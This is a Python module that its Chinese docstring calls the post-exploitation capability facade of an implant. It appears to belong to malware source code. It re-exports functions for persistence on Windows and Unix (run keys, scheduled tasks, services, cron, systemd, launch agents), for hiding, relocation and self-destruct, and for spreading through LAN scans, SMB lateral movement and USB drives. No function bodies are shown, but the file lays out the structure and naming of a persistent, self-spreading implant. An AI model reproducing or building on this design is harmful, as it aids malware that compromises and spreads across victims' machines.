# -*- coding: utf-8 -*-
"""植入体后渗透能力门面（1.1.2 分层解耦）。

实现已拆分到：
    ops_common.py    共享状态/辅助（标记文件、build 标签、_run 等）
    ops_persist.py   persist() 安装编排
    ops_win.py       Windows 持久化 / 事件触发驻留
    ops_linux.py     Unix cron/shellrc/systemd/launchagent
    ops_lifecycle.py 体检/修复/清除（unpersist）
    ops_hide.py      隐藏迁移 / 自毁
    ops_spread.py    LAN / SMB / USB 传播
本文件只做兼容导出，保持 `ops.<name>` 与旧导入路径不变。
"""
from .ops_common import *  # noqa: F401,F403
from .ops_common import (_PERSIST_MARKS, _IS_WIN, _IS_MAC, _bid_tag, set_build_id, _run,  # noqa: F401
                         _self_paths, _launch_cmd, _mark, _raw_marks, _load_marks, _have,
                         _pick_auto_method, _RUN_NAME_POOL, _running_unit_target, _unit_exec_target)
from .ops_persist import persist  # noqa: E402,F401
from .ops_win import (_run_name, _persist_win_run, _persist_startup, _persist_schtask,  # noqa: E402,F401
                      _persist_service, _EVT_TRIGGERS, _TIME_SPECS, _evt_prefix, _evt_add_time,
                      _evt_add_one, _evt_add_process, _ps_quote, _ps_quote_body, _mutex_name,
                      evt_persist, _evt_list, _evt_del)
from .ops_linux import (_persist_cron, _persist_shellrc, _persist_systemd,  # noqa: E402,F401
                        _persist_launchagent)
from .ops_lifecycle import (_run_key_value, persist_alive, already_resident,  # noqa: E402,F401
                            persist_missing, repair_missing,
                            unpersist, _REPAIR_METHOD)
from .ops_hide import (_DEL_HELPER, _schedule_delete, hide_and_relocate,  # noqa: E402,F401
                       self_destruct)
from .ops_spread import (lan_scan, smb_lateral, auto_lateral, usb_spread,  # noqa: E402,F401
                         spread_cmd, _removable_roots, _primary_ip)
